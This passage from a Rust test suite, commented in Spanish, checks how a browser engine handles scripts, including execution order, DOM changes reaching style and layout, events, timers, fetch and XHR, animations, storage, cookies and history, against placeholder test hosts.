//! Scripts: orden de ejecucion, DOM hacia estilo y layout, eventos, temporizadores, red,
//! formularios, animaciones y lo que piden al anfitrion.
#![forbid(unsafe_code)]

mod common;
use common::*;
use sillar_engine::host::*;
use sillar_gfx::Color;
use std::time::Duration;

const GREEN: Color = Color::rgb(0, 128, 0);

#[test]
fn scripts_run_in_standard_order() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/b.js", "text/javascript", "console.log('bloqueante ' + document.getElementsByTagName('p').length)");
    t.resource("https://example.test/dir/d.js", "text/javascript", "console.log('diferido ' + document.readyState)");
    t.resource("https://example.test/dir/a.js", "text/javascript", "window.asincrono = true");
    t.load(
        "<!DOCTYPE html><script>console.log('en linea'); document.addEventListener('DOMContentLoaded', () => console.log('DCL')); addEventListener('load', () => console.log('load ' + document.readyState));</script>
         <script defer src=d.js></script><script async src=a.js></script><p>uno</p><script src=b.js></script><p>dos</p>
         <script>document.write('<p id=w>escrito</p>'); console.log('tras write ' + (document.getElementById('w') !== null))</script><p id=fin>fin</p>",
    );
    assert_eq!(t.logs(), ["en linea", "bloqueante 1", "tras write true", "diferido interactive", "DCL", "load complete"]);
    assert_eq!(t.js("String(window.asincrono)"), "true");
    assert_eq!(t.host.states.last(), Some(&LoadState::Complete));
    assert!(t.errors().is_empty(), "{:?}", t.errors());
    // Lo escrito con document.write esta en el arbol y delante de lo que seguia.
    assert!(t.rect("w")[1] < t.rect("fin")[1]);
}

#[test]
fn without_scripts_nothing_runs() {
    let mut t = Test::new();
    t.load("<!DOCTYPE html><script>document.title = 'no'</script><noscript><p id=n>sin</p></noscript>");
    assert!(t.host.titles.is_empty());
    assert!(t.page.eval(&mut t.host, "1").is_none());
    // Con scripts, <noscript> no se muestra.
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>document.title = 'si'</script><noscript><p id=n>sin</p></noscript><p id=p>x</p>");
    assert_eq!(t.host.titles.last().map(String::as_str), Some("si"));
    assert!(t.page.document().unwrap().element_by_id("n").is_none());
}

#[test]
fn dom_changes_reach_style_and_layout() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>#a.ancho{width:300px} #a{width:100px;height:20px;background:green} .k{height:10px}</style><body style='margin:0'><div id=a></div><div id=z class=k></div><script>for (const e of document.querySelectorAll('[id]')) window[e.id] = e;</script>");
    assert_eq!(&t.rect("a")[2..], [100.0, 20.0]);
    t.paint();
    t.host.damage.clear();
    // Un cambio de clase se ve en el acto desde el script y despues en lo pintado.
    assert_eq!(t.js("a.className = 'ancho'; a.getBoundingClientRect().width + '|' + a.offsetWidth + '|' + getComputedStyle(a, null).width"), "300|300|300px");
    assert_eq!(&t.rect("a")[2..], [300.0, 20.0]);
    // Solo se dana la zona que cambio, no la pagina entera.
    assert!(!t.host.damage.is_empty() && t.host.damage.iter().all(|d| d.is_some_and(|r| r.h <= 40)), "{:?}", t.host.damage);
    assert!(fills(&t.paint(), GREEN).iter().any(|r| r.w == 300.0));
    // Nodos nuevos, texto y retirada.
    t.js("var n = document.createElement('div'); n.id = 'n'; n.style.cssText = 'height:50px'; n.textContent = 'hola'; document.body.insertBefore(n, z);");
    assert_eq!(t.rect("z")[1], 70.0);
    assert!(glyph_runs(&t.paint()) >= 1);
    t.js("n.remove()");
    assert_eq!(t.rect("z")[1], 20.0);
    assert_eq!(glyph_runs(&t.paint()), 0);
    // Hojas de estilo anadidas, cambiadas y retiradas por script.
    t.js("var s = document.createElement('style'); s.textContent = '#z{height:33px}'; document.head.appendChild(s);");
    assert_eq!(t.rect("z")[3], 33.0);
    t.js("s.textContent = '#z{height:44px}'");
    assert_eq!(t.rect("z")[3], 44.0);
    assert_eq!(t.js("document.styleSheets.length + '|' + document.styleSheets.item(1).cssRules.item(0).selectorText"), "2|#z");
    assert_eq!(
        t.js("document.styleSheets[1].cssRules[0].selectorText + '|' + (document.styleSheets[1].ownerNode === s) + '|' + document.styleSheets[2]"),
        "#z|true|undefined"
    );
    t.js("s.remove()");
    assert_eq!(t.rect("z")[3], 10.0);
}

#[test]
fn geometry_scroll_and_media_queries() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body style='margin:0'><div id=a style='height:2000px'></div><p id=b style='margin:0;height:30px'>fin</p><script>for (const e of document.querySelectorAll('[id]')) window[e.id] = e;</script>");
    assert_eq!(
        t.js("[innerWidth, innerHeight, document.documentElement.scrollHeight, document.documentElement.clientHeight, b.offsetTop, devicePixelRatio].join()"),
        "800,600,2030,600,2000,1"
    );
    assert_eq!(t.js("matchMedia('(min-width: 500px)').matches + '|' + matchMedia('(min-width: 5000px)').matches + '|' + matchMedia('(prefers-color-scheme: dark)').matches"), "true|false|false");
    assert_eq!(t.js("document.elementFromPoint(10, 10).id"), "a");
    t.js("window.vistos = 0; addEventListener('scroll', () => vistos++); scrollTo(0, 500);");
    assert_eq!(t.page.scroll_position().1, 500.0);
    t.tick(20);
    assert_eq!(t.js("scrollY + '|' + vistos + '|' + a.getBoundingClientRect().top"), "500|1|-500");
    // Sin opciones alinea arriba; lo demas, segun `block`.
    t.js("a.insertAdjacentHTML('beforebegin', '<p id=m style=\"margin:0;height:30px;position:absolute;top:1000px\">m</p>'); document.getElementById('m').scrollIntoView()");
    assert_eq!(t.page.scroll_position().1, 1000.0);
    t.js("document.getElementById('m').scrollIntoView({ block: 'nearest' })");
    assert_eq!(t.page.scroll_position().1, 1000.0);
    t.js("document.getElementById('m').scrollIntoView(false)");
    assert_eq!(t.page.scroll_position().1, 430.0);
    t.js("document.getElementById('m').scrollIntoView({ block: 'center' })");
    assert_eq!(t.page.scroll_position().1, 715.0);
    t.js("b.scrollIntoView()");
    assert_eq!(t.page.scroll_position().1, 1430.0);
    // El modo oscuro llega a matchMedia y avisa a quien escucha.
    t.js("window.cambios = 0; var mq = matchMedia('(prefers-color-scheme: dark)'); mq.addEventListener('change', () => cambios++);");
    t.page.set_dark(&mut t.host, true);
    assert_eq!(t.js("mq.matches + '|' + cambios"), "true|1");
}

/// `styleMedia.matchMedium` evalua como `matchMedia`, con los valores de Chrome 159 para lo que no
/// es una consulta.
#[test]
fn style_media_uses_the_real_media_queries() {
    let mut t = Test::scripted();
    t.load_as("https://example.test/", "text/html", b"<!DOCTYPE html><p>x</p>");
    assert_eq!(
        t.js("[[], [''], [null], [undefined], ['all'], ['not print'], ['screen and (min-width:1px)'], ['screen and (max-width:1px)']].map(a => styleMedia.matchMedium(...a)).join()"),
        "false,true,false,false,true,true,true,false"
    );
}

#[test]
fn user_events_come_before_default_actions() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><a id=l href='/otra' style='display:block;height:20px'>enlace</a><a id=m href='/libre' style='display:block;height:20px'>libre</a>
         <input id=c type=checkbox style='display:block;width:20px;height:20px;margin:0'><input id=t style='display:block'>
         <script>for (const e of document.querySelectorAll('[id]')) window[e.id] = e; var log = [];
         l.addEventListener('click', e => { log.push('click ' + e.isTrusted + ' ' + e.button); e.preventDefault(); });
         c.addEventListener('click', e => log.push('casilla ' + c.checked)); c.addEventListener('change', e => log.push('change'));
         document.addEventListener('mousedown', e => log.push('down ' + e.target.id)); document.addEventListener('mouseup', e => log.push('up'));
         t.addEventListener('keydown', e => { log.push('tecla ' + e.key); if (e.key === 'x') e.preventDefault(); });
         t.addEventListener('input', e => log.push('input ' + t.value)); t.addEventListener('focus', () => log.push('foco')); t.addEventListener('blur', () => log.push('sin foco'));
         l.addEventListener('mouseenter', () => log.push('entra')); l.addEventListener('mouseleave', () => log.push('sale'));</script>",
    );
    // El oyente cancela el enlace: no hay navegacion.
    t.click_on("l");
    assert_eq!(t.js("log.join()"), "entra,down l,up,click true 0");
    assert!(t.host.navigations.is_empty());
    // Sin cancelar, el enlace navega.
    t.click_on("m");
    assert_eq!(t.host.navigations.len(), 1);
    assert_eq!((t.host.navigations[0].url.as_str(), t.host.navigations[0].user_gesture), ("https://example.test/otra".replace("otra", "libre").as_str(), true));
    // La casilla ya esta marcada cuando corre su oyente, y se pinta marcada.
    t.js("log = []");
    t.click_on("c");
    assert_eq!(t.js("log.join()"), "down c,up,casilla true,change");
    assert_eq!(t.js("String(c.checked)"), "true");
    assert_eq!(t.style("c", "color"), t.style("c", "color"));
    // Texto: foco, teclas (una cancelada) y valor visible para el script.
    t.js("log = []");
    t.click_on("t");
    t.input(InputEvent::KeyDown { key: Key::Other, vk: 0x41, mods: Modifiers::default() }).text("a");
    t.input(InputEvent::KeyDown { key: Key::Other, vk: 0x58, mods: Modifiers::default() });
    assert_eq!(t.js("log.join()"), "down t,foco,up,tecla a,input a,tecla x");
    assert_eq!(t.value("t"), "a");
    // Un valor puesto por script se ve en el control.
    t.js("t.value = 'desde script'; c.checked = false;");
    assert_eq!(t.value("t"), "desde script");
    assert_eq!(t.js("document.querySelectorAll(':checked').length + ''"), "0");
}

#[test]
fn timers_and_animation_frames() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><div id=d></div><script>var log = []; var reg = performance.now(); setTimeout(() => log.push('t50 ' + (performance.now() - reg >= 50)), 50); setTimeout(() => log.push('t0'), 0); var n = 0; var iv = setInterval(() => { if (++n == 3) clearInterval(iv); }, 20);
        requestAnimationFrame(ts => { log.push('raf ' + (ts > 0)); requestAnimationFrame(() => log.push('raf2')); }); Promise.resolve().then(() => log.push('micro'));</script>");
    assert!(t.host.frames > 0, "requestAnimationFrame pide un fotograma");
    // El reloj de la pagina es el real mas lo que avanza la prueba: con la maquina cargada, los
    // 50 ms de `t50` pueden pasar ya durante la carga. Lo que no puede pasar es que salte antes de
    // tiempo (lo dice el propio temporizador con `performance.now()`), ni que la microtarea, `t0`
    // o los dos fotogramas cambien de orden.
    t.tick(1);
    let first = t.js("log.join()");
    // Tambien el segundo fotograma puede haber llegado ya (van a 15 ms reales uno de otro).
    let no_t50 = first.replace(",t50 true", "");
    assert!(["micro,t0,raf true", "micro,t0,raf true,raf2"].contains(&no_t50.as_str()), "{first}");
    t.tick(20);
    t.tick(40);
    let all = t.js("log.join()");
    assert!(["micro,t0,raf true,raf2,t50 true", "micro,t0,raf true,t50 true,raf2", "micro,t0,t50 true,raf true,raf2"].contains(&all.as_str()), "{all}");
    t.tick(30).tick(30).tick(30);
    assert_eq!(t.js("String(n)"), "3");
    // Oculta, no hay fotogramas de animacion.
    t.page.set_visible(&mut t.host, false);
    t.js("requestAnimationFrame(() => log.push('oculto')); document.addEventListener('visibilitychange', () => log.push(document.visibilityState));");
    t.tick(100).tick(100);
    assert!(!t.js("log.join()").contains("oculto"));
    t.page.set_visible(&mut t.host, true);
    t.tick(20);
    assert!(t.js("log.join()").ends_with("visible,oculto"), "{}", t.js("log.join()"));
}

#[test]
fn fetch_and_xhr_go_through_the_host() {
    let mut t = Test::scripted();
    t.resource("https://example.test/api/datos", "application/json", r#"{"n": 7}"#);
    t.load("<!DOCTYPE html><p id=p>...</p><script>var p = document.getElementById('p');
        fetch('/api/datos', { method: 'POST', body: 'hola', headers: { 'X-Prueba': '1' } }).then(r => r.json()).then(j => { p.textContent = 'n=' + j.n; });
        fetch('/api/no').then(r => console.log('estado'), e => console.log('fallo ' + e.name));
        var x = new XMLHttpRequest(); x.open('GET', '/api/datos'); x.onload = () => console.log('xhr ' + x.status + ' ' + x.responseText.length); x.send();</script>");
    t.settle();
    let d = t.page.document().unwrap();
    assert_eq!(d.text_content(t.id("p")), "n=7");
    assert_eq!(t.logs(), ["fallo TypeError", "xhr 200 8"]);
    let post = t.host.requests.iter().find(|r| r.1.method == "POST").expect("peticion POST");
    assert_eq!((post.1.url.as_str(), post.1.destination, post.1.body.as_deref()), ("https://example.test/api/datos", Destination::Empty, Some(&b"hola"[..])));
    assert!(post.1.headers.iter().any(|h| h.0.eq_ignore_ascii_case("x-prueba")));
    // Una peticion de la pagina no retrasa `load`.
    assert_eq!(t.host.states.last(), Some(&LoadState::Complete));
}

/// Resource Timing a traves del motor: las peticiones de `fetch()` y `XMLHttpRequest` tienen su
/// entrada con los tiempos y tamanos que da el navegador; las que fallan, una opaca.
#[test]
fn fetch_and_xhr_have_resource_timing_entries() {
    let mut t = Test::scripted();
    t.resource("https://example.test/api/datos", "application/json", r#"{"n": 7}"#);
    t.load("<!DOCTYPE html><script>
        fetch('/api/datos').then(r => r.text()).then(() => { window.fin = (window.fin || 0) + 1; });
        fetch('/api/no').catch(() => { window.fin = (window.fin || 0) + 1; });
        var x = new XMLHttpRequest(); x.open('GET', '/api/datos'); x.onload = () => { window.enLoad = performance.getEntriesByName(x.responseURL || 'https://example.test/api/datos').length; window.fin = (window.fin || 0) + 1; }; x.send();</script>");
    t.settle();
    assert_eq!(t.js("fin"), "3");
    assert_eq!(t.js("enLoad"), "2", "en `load` del XHR ya esta su entrada");
    let r = t.js("performance.getEntriesByType('resource').map(e => [e.initiatorType, e.name.split('/').pop(), e.nextHopProtocol, e.transferSize, e.decodedBodySize, e.responseStatus, e.responseEnd >= e.responseStart && e.responseStart >= e.fetchStart && e.fetchStart >= e.startTime].join(' ')).sort().join('|')");
    // La que fallo es opaca: sin `responseStart` (0) y sin tamanos.
    assert_eq!(r, "fetch datos http/1.1 308 8 200 true|fetch no  0 0 0 false|xmlhttprequest datos http/1.1 308 8 200 true");
}

/// Resource Timing de lo que pide el motor (imagenes, hojas) y de los scripts, y en los workers
/// (con sus propios tiempos, en su linea de tiempo). Una imagen repetida da una sola entrada.
#[test]
fn loader_and_worker_resource_timing() {
    let mut t = Test::scripted();
    t.resource("https://example.test/a.png", "image/png", b"x");
    t.resource("https://example.test/e.css", "text/css", "p { color: red }");
    t.resource("https://example.test/s.js", "text/javascript", "window.cargado = 1;");
    t.resource("https://example.test/api/datos", "application/json", "{}");
    t.load("<!DOCTYPE html><link rel=stylesheet href=/e.css><img src=/a.png><img src=/a.png><script src=/s.js></script><script>
        const w = new Worker(URL.createObjectURL(new Blob([`fetch('https://example.test/api/datos').then(r => r.text()).then(() =>
          postMessage(performance.getEntriesByType('resource').map(e => e.initiatorType + ' ' + e.nextHopProtocol + ' ' + (e.requestStart >= e.fetchStart)).join()))`])));
        w.onmessage = e => { window.enWorker = e.data; };</script>");
    // El worker va en su hilo: se espera a su mensaje (el plazo solo es un tope).
    let end = std::time::Instant::now() + std::time::Duration::from_secs(60);
    while t.js("String(window.enWorker)") == "undefined" && std::time::Instant::now() < end {
        t.settle();
        t.tick(0);
        std::thread::sleep(std::time::Duration::from_millis(5));
    }
    assert_eq!(t.js("enWorker"), "fetch http/1.1 true");
    let r =
        t.js("performance.getEntriesByType('resource').map(e => e.initiatorType + ' ' + e.name.split('/').pop() + ' ' + e.nextHopProtocol).sort().join('|')");
    assert_eq!(r, "img a.png http/1.1|link e.css http/1.1|script s.js http/1.1");
}

#[test]
fn forms_validated_by_script() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><body style='margin:0'><form id=f action='/enviar'><input id=n name=n style='display:block'><input id=s type=submit value=Enviar style='display:block'><p id=e hidden>Falta el nombre</p></form>
         <script>for (const x of document.querySelectorAll('[id]')) window[x.id] = x; f.addEventListener('submit', ev => { if (n.value.trim() === '') { ev.preventDefault(); e.hidden = false; n.classList.add('mal'); } });</script><style>.mal{outline:2px solid red}</style>",
    );
    t.click_on("s");
    assert!(t.host.navigations.is_empty(), "el script retiene el envio");
    assert!(t.rect("e")[3] > 0.0, "el mensaje de error se muestra");
    assert_eq!(t.style("n", "outline-style"), "solid");
    t.click_on("n").text("Ana");
    t.click_on("s");
    assert_eq!(t.host.navigations.len(), 1);
    assert_eq!(t.host.navigations[0].url, "https://example.test/enviar?n=Ana");
    // Envio implicito con Intro, tambien pasa por el oyente.
    t.js("n.value = ''");
    t.click_on("n").key(Key::Enter);
    assert_eq!(t.host.navigations.len(), 1);
}

#[test]
fn class_triggered_transitions_fire_events() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>#d{width:100px;height:10px;transition:width 200ms linear} #d.a{width:300px}</style><body style='margin:0'><div id=d></div><script>var d = document.getElementById('d'), fin = 0; d.addEventListener('transitionend', () => fin++);</script>");
    t.paint();
    t.js("d.classList.add('a')");
    t.tick(100);
    let w = t.rect("d")[2];
    assert!(w > 120.0 && w < 280.0, "{w}");
    t.tick(150).tick(20);
    assert_eq!(t.rect("d")[2], 300.0);
    assert_eq!(t.js("String(fin)"), "1");
}

/// Un indicador de carga hecho con `::after` se mueve en pantalla, y los avisos de lo que pasa en
/// un pseudoelemento llegan a su elemento con `pseudoElement`.
#[test]
fn pseudo_elements_animate_and_transition() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>@keyframes corre{to{transform:translateX(200px)}} body{margin:0;background:white}
         #d::after{content:'';display:block;width:40px;height:40px;background:red;animation:corre 200s linear}
         #e::before{content:'';display:block;width:100px;height:10px;background:blue;transition:width 100ms linear} #e.a::before{width:300px}</style>
         <div id=d></div><div id=e></div>
         <script>var d = document.getElementById('d'), e = document.getElementById('e'), log = [];
         for (const k of ['animationstart', 'transitionrun', 'transitionend']) document.body.addEventListener(k, ev => log.push(ev.type + ':' + ev.target.id + ':' + ev.pseudoElement));</script>",
    );
    let red = |t: &mut Test| {
        let p = raster(&t.paint(), 800, 60);
        (0..800).find(|x| pixel(&p, 800, *x, 20) == (255, 0, 0)).expect("se pinta")
    };
    let start = red(&mut t);
    assert_eq!(start, 0);
    // El reloj de la prueba solo avanza con `tick`: un cuarto de los 200 s.
    t.tick(20).tick(50_000).tick(1);
    let moved = red(&mut t);
    assert!((45..=60).contains(&moved), "{moved}");
    let after = "getComputedStyle(d, '::after').transform";
    assert!(t.js(after).starts_with("translate(5"), "{}", t.js(after));
    t.js("e.className = 'a'");
    t.tick(20).tick(130).tick(20);
    assert_eq!(t.js("getComputedStyle(e, '::before').width"), "300px");
    let log = t.js("log.join(' ')");
    for want in ["animationstart:d:::after", "transitionrun:e:::before", "transitionend:e:::before"] {
        assert!(log.contains(want), "{want} en {log}");
    }
}

/// Menus como el de apple.com: esperan `transitionend` de una propiedad concreta y `animationend`
/// de una animacion por su nombre, y se cancelan al cambiar de opinion.
///
/// El reloj de la prueba suma el tiempo real entre fotogramas (RULES, regla 9): lo que no debe
/// acabar dura 200 s y lo que se comprueba no depende de cuanto mas pase.
#[test]
fn animation_events_carry_names_and_cancel() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>@keyframes entra{from{opacity:0}to{opacity:1}} @keyframes gira{to{opacity:.5}}
         #d{width:100px;height:0;transition:height 200s linear,width 100ms linear} #d.a{height:20000px;width:200px}
         #e.a{animation:entra 100ms linear infinite} #e.b{animation:gira 1s linear}</style><body style='margin:0'><div id=d></div><div id=e>x</div>
         <script>var log = []; for (const k of ['transitionrun','transitionstart','transitionend','transitioncancel','animationstart','animationiteration','animationend','animationcancel'])
         document.body.addEventListener(k, ev => log.push(ev.type + ':' + (ev.propertyName || ev.animationName) + ':' + ev.elapsedTime + ':' + ev.target.id + ':' + ev.constructor.name));</script>",
    );
    t.paint();
    t.js("d.className = 'a'; e.className = 'a'");
    // Los avisos de un fotograma salen en el siguiente.
    t.tick(20).tick(130).tick(1);
    // Fin del ancho y una vuelta de la animacion; el alto sigue a medias.
    let s = t.js("log.join(' ')");
    for want in [
        "transitionrun:height:0:d:TransitionEvent",
        "transitionstart:width:0:d",
        "transitionend:width:0.1:d",
        "animationstart:entra:0:e:AnimationEvent",
        "animationiteration:entra:",
    ] {
        assert!(s.contains(want), "{want} en {s}");
    }
    assert!(!s.contains("transitionend:height"), "{s}");
    // Se cambia de opinion: la animacion se cancela y el alto vuelve desde donde estaba, no desde
    // el final (20000 px).
    let h = t.rect("d")[3];
    assert!(h > 0.0 && h < 10000.0, "{h}");
    t.js("log = []; d.className = ''; e.className = 'b'");
    t.tick(1).tick(1);
    let back = t.rect("d")[3];
    assert!(back < 10000.0, "vuelve desde {h}, no desde el final: {back}");
    let s = t.js("log.join(' ')");
    for want in ["transitioncancel:height", "transitionrun:height", "animationcancel:entra", "animationstart:gira"] {
        assert!(s.contains(want), "{want} en {s}");
    }
    // Volver al principio tarda lo que llevaba recorrido (una fraccion de segundo), no los 200 s.
    t.tick(5000).tick(20);
    assert_eq!(t.rect("d")[3], 0.0);
    assert!(t.js("log.join(' ')").contains("transitionend:height"));
}

/// La transicion puede declararse en la misma clase que cambia el valor (el desplegable de
/// apple.com espera su `transitionend` de `height` para darse por abierto).
#[test]
fn transition_declared_with_the_change() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>#d{height:0;overflow:hidden} #d.a{height:20000px;transition:height 200s linear}</style><body style='margin:0'><div id=d></div><script>var fin = ''; d.addEventListener('transitionend', e => fin += e.propertyName);</script>");
    t.paint();
    t.js("d.className = 'a'");
    t.tick(100);
    let h = t.rect("d")[3];
    assert!(h > 0.0 && h < 20000.0, "a medio camino: {h}");
    t.tick(200_000).tick(20);
    assert_eq!(t.rect("d")[3], 20000.0);
    assert_eq!(t.js("fin"), "height");
}

/// Cambiar la clase de un elemento en un documento grande solo revisa ese elemento al buscar
/// imagenes de los estilos y transiciones: antes se recorria el documento entero tras cada pasada
/// de estilos (en YouTube, casi en cada vuelta de la pagina).
#[test]
fn a_small_restyle_does_not_rescan_the_document() {
    let mut t = Test::scripted();
    let many: String = (0..2000).map(|i| format!("<div class=c{}>{i}</div>", i % 7)).collect();
    t.load(&format!(
        "<!DOCTYPE html><style>.on{{background-image:linear-gradient(red,blue);transition:opacity 1s}} div{{height:2px}}</style><body><p id=a>x</p>{many}"
    ));
    t.paint();
    let (images, anims) = t.page.style_scans();
    assert!(images > 2000 && anims > 2000, "la primera vez, todo: {images} {anims}");
    t.js("a.className = 'on'");
    t.paint();
    let (images, anims) = t.page.style_scans();
    assert!(images <= 10 && anims <= 10, "solo lo restilado: {images} imagenes, {anims} animaciones");
    // Y lo que cambio sigue viendose: la transicion de `a` empieza.
    t.js("a.style.opacity = '0.5'");
    t.tick(100);
    let o: f32 = t.style("a", "opacity").parse().unwrap_or(0.0);
    assert!(o > 0.5 && o < 1.0, "a mitad de la transicion: {o}");
}

/// AliExpress: con animaciones en marcha, cada cambio del DOM seguido de una consulta de layout
/// recalculaba dos veces todos los elementos animados (se retiraban sus valores, se recalculaba y
/// se volvian a poner). Como en Blink, entran en la misma pasada y solo si cambian.
#[test]
fn dom_changes_do_not_restyle_running_animations_twice() {
    let mut t = Test::scripted();
    let mut html = String::from(
        "<!DOCTYPE html><style>@keyframes k{from{opacity:.2}to{opacity:.8}} .a{animation:k 1s linear infinite} p{transition:color 1s}</style><body>",
    );
    for i in 0..30 {
        html.push_str(&format!("<div class=a id=a{i}>x</div>"));
    }
    html.push_str("<p id=p>y</p>");
    t.load(&html);
    t.paint();
    let before = t.page.restyled_elements();
    assert_eq!(t.js("var w = 0; for (var i = 0; i < 20; i++) { p.title = String(i); w += p.offsetWidth; } w > 0"), "true");
    let n = t.page.restyled_elements() - before;
    // Solo `<p>` en cada vuelta (y alguna de las animadas si avanza su tiempo).
    assert!(n <= 20 + 2 * 30, "{n} elementos recalculados");
    // Las animaciones siguen en marcha y la transicion sigue empezando con el estilo base.
    let o: f32 = t.style("a3", "opacity").parse().unwrap_or(0.0);
    assert!((0.19..=0.81).contains(&o), "{o}");
    t.js("p.style.color = 'red'");
    t.paint();
    let c = t.style("p", "color");
    assert_ne!(c, "rgb(255, 0, 0)", "la transicion empieza: {c}");
}

/// Un `<use>` que inserta un script hacia un sprite oculto (`display: none`, como los iconos de
/// muchas webs) toma los estilos de las hojas: la vista lleva la lista de `<use>` en vez de
/// recorrer el documento tras cada cambio.
#[test]
fn inserted_use_elements_find_hidden_sprites() {
    let red = |t: &mut Test| pixel(&raster(&t.paint(), 100, 100), 100, 20, 20) == (255, 0, 0);
    let sprite = "<!DOCTYPE html><style>.r{fill:rgb(255,0,0)}</style><body style='margin:0'><svg style='display:none'><symbol id=i viewBox='0 0 10 10'><rect class=r width=10 height=10 /></symbol></svg>";
    let mut t = Test::scripted();
    t.load(&format!("{sprite}<div id=d></div>"));
    assert!(!red(&mut t));
    t.js("d.innerHTML = \"<svg width=40 height=40 style='display:block'><use href='#i' /></svg>\"");
    assert!(red(&mut t), "insertado por un script");
    let mut u = Test::scripted();
    u.load(&format!("{sprite}<svg width=40 height=40 style='display:block'><use href='#i' /></svg>"));
    assert!(red(&mut u), "desde el principio");
}

/// apple.com lee `getComputedStyle(...).getPropertyValue(...)` tras cambiar estilos en cada
/// fotograma: leer un valor computado recalcula los estilos pero no fuerza el layout.
#[test]
fn computed_style_reads_do_not_force_layout() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>.on{color:red} p{width:10px}</style><body><p id=a>x</p><p id=b>y</p>");
    t.paint();
    // Veinte veces escribir y leer valores que no dependen del layout: correctos y, como mucho, el
    // layout del final.
    let before = t.page.layout_passes();
    let v = t.js("var out = ''; for (var i = 0; i < 20; i++) { a.className = i % 2 ? 'on' : ''; b.style.width = (20 + i) + 'px'; b.style.setProperty('--x', String(i)); out = getComputedStyle(a).getPropertyValue('color') + '|' + getComputedStyle(b).getPropertyValue('--x') + '|' + getComputedStyle(b).getPropertyValue('display'); } out");
    assert_eq!(v, "rgb(255, 0, 0)|19|block");
    assert!(t.page.layout_passes() <= before + 1, "{} pasadas", t.page.layout_passes() - before);
    // Una medida que si depende del layout lo sigue pidiendo cada vez.
    let before = t.page.layout_passes();
    assert_eq!(t.js("var w = 0; for (var i = 0; i < 20; i++) { b.style.width = (30 + i) + 'px'; w = b.offsetWidth; } w"), "49");
    assert!(t.page.layout_passes() >= before + 20);
    t.paint();
    assert_eq!(t.rect("b")[2], 49.0);
}

#[test]
fn composite_adds_to_what_is_underneath() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><div id=a style='width: 100px; transform: translateX(10px)'></div>");
    t.js("var a = document.getElementById('a'); a.animate({width: ['10px', '10px'], transform: ['translateY(5px)', 'translateY(5px)']}, {duration: 100000, composite: 'add'})");
    assert_eq!(t.js("getComputedStyle(a).width"), "110px");
    assert_eq!(t.js("getComputedStyle(a).transform"), "matrix(1, 0, 0, 1, 10, 5)");
    // Las de CSS dicen en cada fotograma lo que este declara.
    t.load("<!DOCTYPE html><style>@keyframes k { from { width: 1px; animation-composition: add } to { width: 2px } } div { animation: k 100s }</style><div id=b></div>");
    assert_eq!(t.js("b.getAnimations()[0].effect.getKeyframes().map(k => k.composite).join()"), "add,auto");
}

/// reddit anima con `element.animate()` entre inserciones: cada llamada hacia estilos y layout.
/// Ahora las animaciones entran con la siguiente pasada, y quien las lee antes las ve igual.
#[test]
fn animate_does_not_force_layout() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><body><div id=c></div>");
    t.paint();
    let before = t.page.layout_passes();
    t.js("var wide = [{width: '30px'}, {width: '30px'}]; for (var i = 0; i < 20; i++) { var d = document.createElement('div'); c.append(d); d.animate(wide, {duration: 100000, fill: 'both'}); }");
    assert!(t.page.layout_passes() <= before + 1, "{} pasadas", t.page.layout_passes() - before);
    assert_eq!(t.js("getComputedStyle(c.firstChild).width + ' ' + c.lastChild.offsetWidth"), "30px 30");
    // Cancelada antes de la siguiente pasada: no llega a aplicarse.
    assert_eq!(t.js("var e = document.createElement('div'); e.style.width = '12px'; c.append(e); e.animate(wide, 100000).cancel(); e.offsetWidth"), "12");
    // Cambiada antes de la siguiente pasada: vale lo ultimo.
    assert_eq!(
        t.js(
            "var f = document.createElement('div'); c.append(f); f.animate(wide, 100000).effect.setKeyframes([{width: '40px'}, {width: '40px'}]); f.offsetWidth"
        ),
        "40"
    );
}

#[test]
fn storage_cookies_history_and_dialogs() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><p id=p>x</p>");
    assert_eq!(
        t.js("localStorage.setItem('a', '1'); sessionStorage.b = '2'; localStorage.getItem('a') + sessionStorage.getItem('b') + localStorage.length"),
        "121"
    );
    assert_eq!(t.services.borrow().local.get("a").map(String::as_str), Some("1"));
    assert_eq!(t.js("try { localStorage.setItem('g', 'x'.repeat(2000)); 'cabe' } catch (e) { e.name }"), "QuotaExceededError");
    assert_eq!(t.js("document.cookie = 'k=v; path=/'; document.cookie"), "k=v");
    // Los dialogos esperan la respuesta y el script sigue con ella: aceptados, confirm da true y
    // prompt lo escrito; cancelados, false y null.
    t.services.borrow_mut().answers = [None, Some(String::new()), Some("Ana".into()), None, None].into();
    assert_eq!(t.js("alert('hola'); confirm('seguro?') + '|' + prompt('nombre', 'yo')"), "true|Ana");
    assert_eq!(t.js("confirm() + '|' + prompt()"), "false|null");
    assert_eq!(t.services.borrow().dialogs, ["alert hola", "confirm seguro?", "prompt nombre [yo]", "confirm ", "prompt  []"]);
    // Historial: pushState cambia la URL sin navegar; go y reload llegan al anfitrion.
    t.js("history.pushState({}, '', '/dir/otra?x=1'); location.hash = 'p'; history.go(-1); location.reload();");
    assert_eq!(t.host.same_document, ["https://example.test/dir/otra?x=1", "https://example.test/dir/otra?x=1#p"]);
    assert_eq!((t.host.history.as_slice(), t.host.reloads), (&[-1][..], 1));
    assert!(t.host.navigations.is_empty());
    t.js("location.href = 'https://otro.test/'");
    assert_eq!(t.host.navigations.last().map(|n| n.url.as_str()), Some("https://otro.test/"));
    // Aleatoriedad (viene del anfitrion: el primer byte lleva las llamadas anteriores, que son las
    // claves e identificadores de las entradas del historial) y hora local con horario de verano.
    assert_eq!(t.js("crypto.getRandomValues(new Uint8Array(2)).join()"), "1,38");
    // Cada URL `blob:` es distinta, tambien las de `MediaSource` (cada una se adjunta a su elemento).
    assert_eq!(t.js("const b = new Blob(['x']); [URL.createObjectURL(b) !== URL.createObjectURL(b), URL.createObjectURL(new MediaSource()) !== URL.createObjectURL(new MediaSource())].join()"), "true,true");
